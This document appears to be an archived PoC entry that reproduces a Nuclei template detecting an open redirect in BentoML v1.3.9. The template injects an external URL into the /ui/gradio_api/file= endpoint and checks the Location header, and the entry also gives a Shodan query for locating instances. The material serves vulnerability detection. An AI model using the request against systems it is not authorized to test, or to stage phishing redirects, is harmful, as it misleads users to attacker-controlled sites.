---
title: 'bentoml-open-redirect: BentoML v1.3.9 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: bentoml
product: BentoML
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/bentoml-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/3Is7dxEiyfmIfCWE1ZGZ9EwRt_qaCE7hOzJHlsESKXIhw5KK53EDm8BGJFmglI23-cfBvXIrKNxuDHzLs2SRcvutN-k
references: []
---

# bentoml-open-redirect: BentoML v1.3.9 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3Is7dxEiyfmIfCWE1ZGZ9EwRt_qaCE7hOzJHlsESKXIhw5KK53EDm8BGJFmglI23-cfBvXIrKNxuDHzLs2SRcvutN-k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：BentoML
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

An open redirect vulnerability exists in BentoML v1.3.9, where the file parameter in the /ui/gradio_api/file= endpoint can be manipulated to redirect users to malicious websites. This could facilitate phishing attacks by tricking users into visiting attacker-controlled URLs.

## PoC

```yaml
id: bentoml-open-redirect

info:
  name: BentoML v1.3.9 - Open Redirect
  author: DhiyaneshDK
  severity: medium
  description: |
    An open redirect vulnerability exists in BentoML v1.3.9, where the file parameter in the /ui/gradio_api/file= endpoint can be manipulated to redirect users to malicious websites. This could facilitate phishing attacks by tricking users into visiting attacker-controlled URLs.
  impact: |
    Unauthenticated attackers can redirect users to malicious URLs via the file parameter, facilitating phishing attacks.
  remediation: |
    Update BentoML to a version newer than v1.3.9.
  reference:
    - https://huntr.com/bounties/2a284ff6-cc6c-4a10-b72e-1bb31c842bca
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"BentoML"
  tags: gradio,redirect,oss,bentoml,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ui/gradio_api/file=https://oast.me"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)oast\.me.*$'
# digest: 4a0a00473045022100837c8ee2e25c86f45d12c398078b4abf73de3c7e397410b654fb95201f05597d02204476b9576da21f34c8adb7713e6aa8d1e5b185a5745b5b9631abbd19dccb515d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_bentoml-open-redirect-bentoml-v1-3-9-open-redirect.yaml`](../../pocs/2026/2026_bentoml-open-redirect-bentoml-v1-3-9-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/bentoml-open-redirect.yaml
- 无
